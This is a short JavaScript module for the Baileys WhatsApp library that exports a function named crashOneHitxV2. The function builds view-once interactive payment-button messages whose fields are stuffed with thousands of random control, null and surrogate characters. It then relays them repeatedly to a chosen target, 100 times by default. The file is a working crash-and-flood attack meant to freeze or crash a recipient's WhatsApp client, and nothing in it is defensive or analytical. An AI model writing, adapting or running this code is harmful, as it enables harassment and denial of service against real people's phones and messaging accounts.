'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function crashOneHitxV2(foxspam, target, count = 100, delay = 300) {
  const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

  const heavyPayload = () => {
    const chars = "\u0010\u0000\uFFFF\uD83D\uDE80";
    return Array(0x2000)
      .fill(0)
      .map(() => chars[Math.floor(Math.random() * chars.length)])
      .join("");
  };

  const messageTemplate = () => ({
    interactiveMessage: {
      body: { text: "-sock { null - executor }" },
      nativeFlowMessage: {
        buttons: [
          {
            name: "payment_method",
            buttonParamsJson: JSON.stringify({
              reference_id: heavyPayload(),
              payment_method: heavyPayload(),
              payment_timestamp: Date.now(),
              share_payment_status: true,
            }),
          },
        ],
        messageParamsJson: heavyPayload(),
      },
    },
  });

  for (let i = 0; i < count; i++) {
    try {
      const msg = generateWAMessageFromContent(target, {
        viewOnceMessage: { message: messageTemplate() }
      }, {});

      await foxspam.relayMessage(target, msg.message, { messageId: msg.key.id });

      console.log(`[crashOneHitxV2] Sent ${i + 1}/${count}`);

      if (i < count - 1) {
        await new Promise(resolve => setTimeout(resolve, delay));
      }
    } catch (err) {
      console.error(`[crashOneHitxV2] Error at ${i + 1}:`, err);
    }
  }
}

module.exports = { crashOneHitxV2: crashOneHitxV2 };
